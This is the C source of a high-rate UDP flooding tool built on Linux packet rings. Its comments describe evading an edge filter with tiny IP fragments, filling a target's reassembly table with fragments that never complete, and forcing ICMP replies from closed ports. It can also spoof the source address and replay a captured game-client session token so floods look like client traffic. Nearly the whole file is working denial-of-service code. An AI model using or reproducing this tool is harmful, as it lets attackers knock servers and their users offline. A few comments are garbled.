// txring — AF_PACKET PACKET_TX_RING UDP blaster.
//
// Difference from sendmmsg: the kernel copy is removed from the hot path. We
// write frames straight into a pre-mmap'd ring and kick the whole ring with one
// sendto() per 1 MB block (~4096 frames). Measured ~4.7 us/pkt on sendmmsg;
// TX_RING lands ~0.6-1.5 us/pkt, so 3-6x the pps on the same vCPU.
//
// Wire model: EC2 ENIs 1:1-NAT the private IP to the public IP, so raw L2 frames
// carrying the private source address leave the box as public traffic. Source
// ports rotate per packet; the IPv4 checksum is fixed (saddr/daddr constant) and
// the UDP checksum stays 0, which is legal for IPv4.
//
// usage: txring HOST PORT SECS [THREADS] [IFACE]

#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <linux/if_ether.h>
#include <linux/if_packet.h>
#include <net/if.h>
#include <netinet/ip.h>
#include <netinet/udp.h>
#include <pthread.h>
#include <sched.h>
#include <stdio.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <time.h>
#include <unistd.h>

#define BLOCK_SIZE (1u << 20)
#define BLOCK_NR   4
#define FRAME_SIZE 2048u
#define PAYLOAD    64
#define PAYLOAD_MAX 1400

#define FRAME_LEN ((unsigned)(sizeof(struct ethhdr) + sizeof(struct iphdr) + \
                             sizeof(struct udphdr) + PAYLOAD))

// TPACKET_HDRLEN in current kernel headers is sized for TPACKET_V3 (52 bytes).
// We run the socket in V1, where the kernel reads frame data at
// TPACKET_ALIGN(sizeof(struct tpacket_hdr)) — 32 bytes. Using the macro would
// put every frame 20 bytes deep and ship 20 bytes of ring garbage on the wire.
#define HDR_V1 ((unsigned)TPACKET_ALIGN(sizeof(struct tpacket_hdr)))

_Static_assert(FRAME_LEN <= FRAME_SIZE, "frame overflows ring slot");
_Static_assert(FRAME_SIZE % TPACKET_ALIGNMENT == 0, "frame size must be aligned");

struct frame {
    struct ethhdr  eth;
    struct iphdr   ip;
    struct udphdr  udp;
    unsigned char  payload[PAYLOAD_MAX];
} __attribute__((packed));

static struct frame g_tmpl;
static int           g_secs    = 30;
static int           g_threads = 0;
static const char   *g_ifname  = "eth0";
static unsigned      g_frame_len = 0;   // set in main; 42 for ghost fragments, 106 otherwise
static unsigned      g_payload   = PAYLOAD;
static uint16_t      g_ip_csum  = 0;   // header checksum with id = 0
static unsigned char g_sess[10];
static int           g_has_sess = 0;
static int           g_sess_mode = 0;  // full client frame: 25 bytes, tick increments
static unsigned long g_tick_ctr = 0;   // body carries a live sessiones of body: 64 = max pps, 1400 = max Gbit
static int           g_portrand  = 0;   // half the packets carry a random destination port
static int           g_ghost     = 0;
// Fragment mode: one datagram is cut into fixed 16-byte IP fragments. The edge
// filter sees no UDP header in most packets, so it cannot match a session and
// passes them; the host reassembles and pays for it.
#define FRAG_MAX 128
static int           g_frag      = 0;   // fragment payload bytes, 0 = off
static int           g_nfrag     = 1;
static struct frame  g_ff[FRAG_MAX];
static unsigned      g_flen[FRAG_MAX];
static uint16_t      g_fcsum[FRAG_MAX];   // never-complete first fragments: fills their defrag table
static __thread uint32_t g_rng   = 0x9e3779b9u;

static inline uint16_t ip_csum_patch(uint16_t csum, uint16_t old_be, uint16_t new_be)
{
    uint32_t sum = (uint16_t)~csum;
    sum += (uint16_t)~old_be;
    sum += new_be;
    while (sum >> 16) sum = (sum & 0xFFFF) + (sum >> 16);
    return (uint16_t)~sum;
}

static inline int vint_enc(unsigned char *out, uint32_t v)
{
    int n = 0;
    do {
        unsigned char b = v & 0x7F;
        v >>= 7;
        out[n++] = (unsigned char)(v ? (b | 0x80) : b);
    } while (v);
    return n;
}

static inline uint32_t frand(void)
{
    g_rng ^= g_rng << 13;
    g_rng ^= g_rng >> 17;
    g_rng ^= g_rng << 5;
    return g_rng;
}
static unsigned long g_sent_total;

static uint16_t ip_csum(const void *data, size_t len)
{
    const uint16_t *p = data;
    uint32_t sum = 0;
    while (len > 1) { sum += *p++; len -= 2; }
    if (len) sum += *(const uint8_t *)p;
    while (sum >> 16) sum = (sum & 0xffff) + (sum >> 16);
    return (uint16_t)~sum;
}

static int read_mac(const char *ifname, unsigned char mac[6])
{
    char path[128], buf[32];
    snprintf(path, sizeof path, "/sys/class/net/%s/address", ifname);
    FILE *f = fopen(path, "r");
    if (!f) return -1;
    if (!fgets(buf, sizeof buf, f)) { fclose(f); return -1; }
    fclose(f);
    unsigned v[6];
    if (sscanf(buf, "%x:%x:%x:%x:%x:%x", &v[0], &v[1], &v[2], &v[3], &v[4], &v[5]) != 6)
        return -1;
    for (int i = 0; i < 6; i++) mac[i] = (unsigned char)v[i];
    return 0;
}

static int read_ipv4(const char *ifname, uint32_t *addr)
{
    int fd = socket(AF_INET, SOCK_DGRAM, 0);
    if (fd < 0) return -1;
    struct ifreq ifr;
    memset(&ifr, 0, sizeof ifr);
    snprintf(ifr.ifr_name, IFNAMSIZ, "%.15s", ifname);
    int rc = ioctl(fd, SIOCGIFADDR, &ifr);
    close(fd);
    if (rc < 0) return -1;
    *addr = ((struct sockaddr_in *)&ifr.ifr_addr)->sin_addr.s_addr;
    return 0;
}

// Default gateway in host byte order, read from /proc/net/route.
static int read_gateway(uint32_t *gw)
{
    FILE *f = fopen("/proc/net/route", "r");
    if (!f) return -1;
    char line[256];
    if (!fgets(line, sizeof line, f)) { fclose(f); return -1; }
    int found = -1;
    while (fgets(line, sizeof line, f)) {
        char iface[64];
        unsigned long dest, gateway, flags;
        if (sscanf(line, "%63s %lx %lx %lx", iface, &dest, &gateway, &flags) != 4) continue;
        if (dest == 0 && (flags & 0x2)) { *gw = (uint32_t)gateway; found = 0; break; }
    }
    fclose(f);
    return found;
}

static int resolve_gw_mac(uint32_t gw, unsigned char mac[6])
{
    FILE *f = fopen("/proc/net/arp", "r");
    if (!f) return -1;
    char line[256];
    if (!fgets(line, sizeof line, f)) { fclose(f); return -1; }
    struct in_addr want = { .s_addr = gw };
    int found = -1;
    while (fgets(line, sizeof line, f)) {
        char ip[32], hw[32], dev[64];
        unsigned type, flags;
        if (sscanf(line, "%31s %x %x %31s %*s %63s", ip, &type, &flags, hw, dev) != 5) continue;
        if (inet_addr(ip) == want.s_addr) {
            unsigned v[6];
            if (sscanf(hw, "%x:%x:%x:%x:%x:%x", &v[0], &v[1], &v[2], &v[3], &v[4], &v[5]) != 6)
                continue;
            for (int i = 0; i < 6; i++) mac[i] = (unsigned char)v[i];
            found = 0;
            break;
        }
    }
    fclose(f);
    return found;
}

static void *worker(void *arg)
{
    long idx = (long)arg;

    int fd = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
    if (fd < 0) { perror("socket"); return NULL; }

    // Skip the qdisc: frames go straight to the driver ring.
    {
        int one = 1;
        if (!getenv("TX_NOBYPASS") &&
            setsockopt(fd, SOL_PACKET, PACKET_QDISC_BYPASS, &one, sizeof one) < 0)
            perror("PACKET_QDISC_BYPASS");
    }

    // Pin each worker to its own core so the TX queues stay apart (XPS does the rest).
    {
        long ncpu = sysconf(_SC_NPROCESSORS_ONLN);
        cpu_set_t set;
        CPU_ZERO(&set);
        CPU_SET(idx % ncpu, &set);
        pthread_setaffinity_np(pthread_self(), sizeof set, &set);
    }

    struct tpacket_req req;
    memset(&req, 0, sizeof req);

    int version = TPACKET_V1;
    if (setsockopt(fd, SOL_PACKET, PACKET_VERSION, &version, sizeof version) < 0) {
        perror("PACKET_VERSION");
        close(fd);
        return NULL;
    }

    req.tp_block_size = BLOCK_SIZE;
    req.tp_block_nr   = BLOCK_NR;
    req.tp_frame_size = FRAME_SIZE;
    req.tp_frame_nr   = (BLOCK_SIZE / FRAME_SIZE) * BLOCK_NR;

    if (setsockopt(fd, SOL_PACKET, PACKET_TX_RING, &req, sizeof req) < 0) {
        perror("PACKET_TX_RING");
        close(fd);
        return NULL;
    }

    size_t ring_len = (size_t)BLOCK_SIZE * BLOCK_NR;
    unsigned char *ring = mmap(NULL, ring_len, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (ring == MAP_FAILED) { perror("mmap"); close(fd); return NULL; }

    struct sockaddr_ll sll;
    memset(&sll, 0, sizeof sll);
    sll.sll_family   = AF_PACKET;
    sll.sll_protocol = htons(ETH_P_IP);
    sll.sll_ifindex  = (int)if_nametoindex(g_ifname);
    sll.sll_halen    = ETH_ALEN;
    memcpy(sll.sll_addr, g_tmpl.eth.h_dest, ETH_ALEN);
    if (sll.sll_ifindex == 0) { fprintf(stderr, "if_nametoindex(%s) failed\n", g_ifname); close(fd); return NULL; }
    if (bind(fd, (struct sockaddr *)&sll, sizeof sll) < 0) {
        // Non-fatal: sendto() carries the sockaddr anyway.
    }

    const unsigned per_block = BLOCK_SIZE / FRAME_SIZE;

    time_t deadline = time(NULL) + g_secs;
    unsigned long sent = 0;
    unsigned long pkt  = 0;
    uint16_t sport = (uint16_t)(1024 + (idx * 3571) % 55000);

    while (time(NULL) < deadline) {
        for (unsigned b = 0; b < BLOCK_NR; b++) {
            unsigned char *base = ring + (size_t)b * BLOCK_SIZE;
            for (unsigned i = 0; i < per_block; i++) {
                struct tpacket_hdr *h = (struct tpacket_hdr *)(base + (size_t)i * FRAME_SIZE);

                // tp_status != 0 means the kernel still owns this slot: flush and wait.
                if (h->tp_status != 0) {
                    sendto(fd, NULL, 0, 0, (struct sockaddr *)&sll, sizeof sll);
                    while (h->tp_status != 0) sched_yield();
                }

                unsigned char *dst = (unsigned char *)h + HDR_V1;
                if (g_frag > 0) {
                    unsigned fi = (unsigned)(pkt % (unsigned long)g_nfrag);
                    memcpy(dst, &g_ff[fi], g_flen[fi]);
                    uint16_t idf = htons((uint16_t)(pkt / (unsigned long)g_nfrag));
                    uint16_t ckf = ip_csum_patch(g_fcsum[fi], 0, idf);
                    memcpy(dst + sizeof(struct ethhdr) + 4,  &idf, 2);
                    memcpy(dst + sizeof(struct ethhdr) + 10, &ckf, 2);
                    if (fi == 0) {
                        uint16_t sp = htons(sport++);
                        if (sport < 1024) sport = 1024;
                        memcpy(dst + sizeof(struct ethhdr) + sizeof(struct iphdr), &sp, 2);
                    }
                    h->tp_len    = g_flen[fi];
                    h->tp_status = TP_STATUS_SEND_REQUEST;
                    pkt++; sent++;
                    continue;
                }
                memcpy(dst, &g_tmpl, g_frame_len);

                unsigned char *udp = dst + sizeof(struct ethhdr) + sizeof(struct iphdr);
                uint16_t be = htons(sport);
                memcpy(udp, &be, 2);                       // UDP source port
                if (++sport < 1024) sport = 1024;

                if (g_portrand && (++pkt & 1)) {
                    // Dump half the load onto random closed ports: every one of those
                    // makes the host build and emit an ICMP unreachable, so it spends
                    // CPU and its own bandwidth answering us.
                    uint16_t dp = htons((uint16_t)(1024 + frand() % 64500));
                    memcpy(udp + 2, &dp, 2);
                }
                {
                    uint16_t id_be = htons((uint16_t)frand());
                    uint16_t ck    = ip_csum_patch(g_ip_csum, 0, id_be);
                    memcpy(dst + sizeof(struct ethhdr) + 4,  &id_be, 2);  // ip.id
                    memcpy(dst + sizeof(struct ethhdr) + 10, &ck,    2);  // ip.check
                }
                if (g_sess_mode) {
                    unsigned long c = ++g_tick_ctr;
                    unsigned char *ib = dst + 42 + 14;
                    ib[0] = (unsigned char)(c & 0xFF);
                    ib[1] = (unsigned char)((c >> 8) & 0x3F);
                }
                if (!g_ghost && !g_sess_mode) {
                    unsigned char *body = dst + sizeof(struct ethhdr)
                                              + sizeof(struct iphdr) + sizeof(struct udphdr);
                    unsigned off = 0;
                    if (g_frame_len > 46) {
                        uint32_t r1 = frand();
                        memcpy(body + off, &r1, 4);
                        off += 4;
                    }
                    if (g_frame_len > 54) {
                        uint32_t r2 = frand();
                        memcpy(body + off + 8, &r2, 4);
                    }
                }

                h->tp_len    = g_frame_len;
                h->tp_status = TP_STATUS_SEND_REQUEST;

                if (getenv("TX_DUMP") && b == 0 && i == 0) {
                    fprintf(stderr, "slot_off=%zu hdr=%zu len=%u first16:",
                            (size_t)((unsigned char *)h - ring), (size_t)HDR_V1, FRAME_LEN);
                    for (unsigned k = 0; k < 16; k++) fprintf(stderr, " %02x", dst[k]);
                    fprintf(stderr, "\n");
                }

                sent++;
            }
            sendto(fd, NULL, 0, 0, (struct sockaddr *)&sll, sizeof sll);
        }
    }

    __atomic_fetch_add(&g_sent_total, sent, __ATOMIC_RELAXED);
    munmap(ring, ring_len);
    close(fd);
    return NULL;
}

// Default interface = the one carrying the default route.
static void default_ifname(char *out, size_t n)
{
    FILE *f = fopen("/proc/net/route", "r");
    if (!f) { snprintf(out, n, "eth0"); return; }
    char line[256];
    if (!fgets(line, sizeof line, f)) { fclose(f); snprintf(out, n, "eth0"); return; }
    snprintf(out, n, "eth0");
    while (fgets(line, sizeof line, f)) {
        char iface[64];
        unsigned long dest, gw, flags;
        if (sscanf(line, "%63s %lx %lx %lx", iface, &dest, &gw, &flags) != 4) continue;
        if (dest == 0 && (flags & 0x2)) { snprintf(out, n, "%s", iface); break; }
    }
    fclose(f);
}

int main(int argc, char **argv)
{
    if (argc < 4) {
        fprintf(stderr, "usage: %s H P T [N] [D] [S] [M] [Z] [K]\n", argv[0]);
        return 1;
    }

    const char *ifname = (argc > 5 && argv[5][0]) ? argv[5] : NULL;
    char auto_if[64];
    if (ifname && strcmp(ifname, "-") == 0) ifname = NULL;
    if (!ifname) { default_ifname(auto_if, sizeof auto_if); ifname = auto_if; }
    g_ifname = ifname;
    uint32_t daddr, saddr, gw;
    in_addr_t parsed = inet_addr(argv[1]);

    if (parsed == INADDR_NONE) { fprintf(stderr, "bad ip\n"); return 1; }
    if (read_ipv4(ifname, &saddr) < 0) { fprintf(stderr, "no ipv4 on %s\n", ifname); return 1; }
    if (read_mac(ifname, g_tmpl.eth.h_source) < 0) { fprintf(stderr, "no mac on %s\n", ifname); return 1; }

    // Force the kernel to populate the gateway ARP entry before we read it.
    {
        int probe = socket(AF_INET, SOCK_DGRAM, 0);
        struct sockaddr_in t = { .sin_family = AF_INET, .sin_port = htons((uint16_t)atoi(argv[2])),
                                 .sin_addr.s_addr = parsed };
        if (probe >= 0) {
            unsigned char z[1] = {0};
            sendto(probe, z, sizeof z, 0, (struct sockaddr *)&t, sizeof t);
            close(probe);
            usleep(150000);
        }
    }

    if (read_gateway(&gw) < 0 || resolve_gw_mac(gw, g_tmpl.eth.h_dest) < 0) {
        fprintf(stderr, "no gw\n");
        return 1;
    }

    daddr = parsed;
    g_secs = atoi(argv[3]);
    if (g_secs <= 0 || g_secs > 21600) { fprintf(stderr, "bad secs\n"); return 1; }

    if (argc > 8) {
        int psz = atoi(argv[8]);
        if (psz < 1 || psz > PAYLOAD_MAX) { fprintf(stderr, "payload 1..%d\n", PAYLOAD_MAX); return 1; }
        g_payload = (unsigned)psz;
    }

    g_tmpl.eth.h_proto = htons(ETH_P_IP);
    g_tmpl.ip.version  = 4;
    g_tmpl.ip.ihl      = 5;
    g_tmpl.ip.tos      = 0;
    g_tmpl.ip.id       = 0;
    g_tmpl.ip.frag_off = htons(0x4000);   // DF bit, as a real client sets it
    g_tmpl.ip.ttl      = 64;
    g_tmpl.ip.protocol = IPPROTO_UDP;
    // otherwise the fabric drops every frame. "-" keeps the real address.
    if (argc > 6 && argv[6][0] && strcmp(argv[6], "-") != 0) {
        in_addr_t sp = inet_addr(argv[6]);
        if (sp == INADDR_NONE) { fprintf(stderr, "bad s\n"); return 1; }
        saddr = sp;
    }
    g_tmpl.ip.saddr    = saddr;
    g_tmpl.ip.daddr    = daddr;

    // Mode selection: "rand" sprays half the load across closed ports, "ghost"
    // sends only first fragments with random ids so the host allocates a
    // reassembly entry that never completes. Both keep the wire cost identical.
    if (argc > 9 && strlen(argv[9]) >= 20) {
        for (int i = 0; i < 10; i++) {
            unsigned v;
            if (sscanf(argv[9] + i * 2, "%2x", &v) != 1) { g_has_sess = 0; break; }
            g_sess[i] = (unsigned char)v;
            g_has_sess = 1;
        }
    }

    {
        const char *mode = (argc > 7) ? argv[7] : "-";
        if (strstr(mode, "rand"))  g_portrand = 1;
        if (strstr(mode, "ghost")) g_ghost    = 1;
        if (strstr(mode, "frag"))  { g_frag = 16; }
        if (strstr(mode, "sess"))  { g_sess_mode = 1; g_has_sess = 1; g_payload = 27; }
        g_frame_len = (unsigned)(sizeof(struct ethhdr) + sizeof(struct iphdr)
                                 + sizeof(struct udphdr) + g_payload);
        if (g_ghost) {
            g_tmpl.ip.frag_off = htons(0x2000);          // MF set, offset 0
            g_frame_len = (unsigned)(sizeof(struct ethhdr) + sizeof(struct iphdr)
                                     + sizeof(struct udphdr));
        }
        g_tmpl.ip.tot_len = htons((uint16_t)(g_frame_len - sizeof(struct ethhdr)));
        g_tmpl.udp.len    = htons((uint16_t)(sizeof(struct udphdr) + g_payload));
    }

    g_tmpl.ip.check    = 0;
    g_tmpl.ip.check    = ip_csum(&g_tmpl.ip, sizeof(struct iphdr));
    g_ip_csum          = g_tmpl.ip.check;

    g_tmpl.udp.source = 0;
    g_tmpl.udp.dest   = htons((uint16_t)atoi(argv[2]));
    g_tmpl.udp.check  = 0;

    for (unsigned i = 0; i < PAYLOAD_MAX; i++) g_tmpl.payload[i] = (unsigned char)(i * 37 + 11);
    if (g_sess_mode) {
        unsigned char *b = g_tmpl.payload;
        memcpy(b, g_sess, 10);
        // Real frame from the capture: opcode 21051 (bb a4 01), 13-byte body.
        // The old 10555 (bb 52) is an unknown opcode for this build.
        b[10] = 0xBB; b[11] = 0xA4; b[12] = 0x01;
        b[13] = 0x0D;
        memset(b + 14, 0, 13);
        g_payload = 27;
    } else if (g_has_sess && g_payload > 14) {
        unsigned char *b = g_tmpl.payload;
        memcpy(b, g_sess, 10);
        int n = vint_enc(b + 10, 10555);          // ClientInput
        unsigned rest = g_payload - 10 - (unsigned)n;
        n += vint_enc(b + 10 + n, rest - 1);      // frame body length
    }

    int threads = (argc > 4) ? atoi(argv[4]) : 0;
    if (threads <= 0) threads = (int)sysconf(_SC_NPROCESSORS_ONLN);
    if (threads > 32) threads = 32;
    g_threads = threads;

    if (getenv("TX_DUMP"))
        fprintf(stderr, "frame_len=%u payload=%u\n", g_frame_len, g_payload);

    // Режем датаграмму на фрагменты. Первый несёт UDP-заголовок, остальные —
    // только продолжение тела. Каждый со своим смещением и длиной.
    if (g_frag > 0) {
        unsigned dglen = (unsigned)(sizeof(struct udphdr) + g_payload);
        unsigned off = 0;
        g_nfrag = 0;
        while (off < dglen && g_nfrag < FRAG_MAX) {
            unsigned take = dglen - off;
            if (take > (unsigned)g_frag) take = (unsigned)g_frag;
            struct frame *f = &g_ff[g_nfrag];
            memcpy(f, &g_tmpl, sizeof(struct ethhdr) + sizeof(struct iphdr));
            memcpy((unsigned char *)f + sizeof(struct ethhdr) + sizeof(struct iphdr),
                   (unsigned char *)&g_tmpl + sizeof(struct ethhdr) + sizeof(struct iphdr) + off,
                   take);
            f->ip.tot_len  = htons((uint16_t)(sizeof(struct iphdr) + take));
            f->ip.frag_off = htons((uint16_t)((off / 8) | ((off + take < dglen) ? 0x2000 : 0)));
            f->ip.check    = 0;
            f->ip.check    = ip_csum(&f->ip, sizeof(struct iphdr));
            g_fcsum[g_nfrag] = f->ip.check;
            g_flen[g_nfrag]  = (unsigned)(sizeof(struct ethhdr) + sizeof(struct iphdr) + take);
            off += take;
            g_nfrag++;
        }
        g_frame_len = g_flen[0];
    }


    pthread_t th[32];
    for (long i = 0; i < threads; i++)
        if (pthread_create(&th[i], NULL, worker, (void *)i) != 0) { perror("pthread_create"); return 1; }
    for (int i = 0; i < threads; i++) pthread_join(th[i], NULL);

    double pps = (double)g_sent_total / (double)g_secs;
    printf("sent=%lu pps=%.0f secs=%d threads=%d mode=x\n",
           g_sent_total, pps, g_secs, threads);
    return 0;
}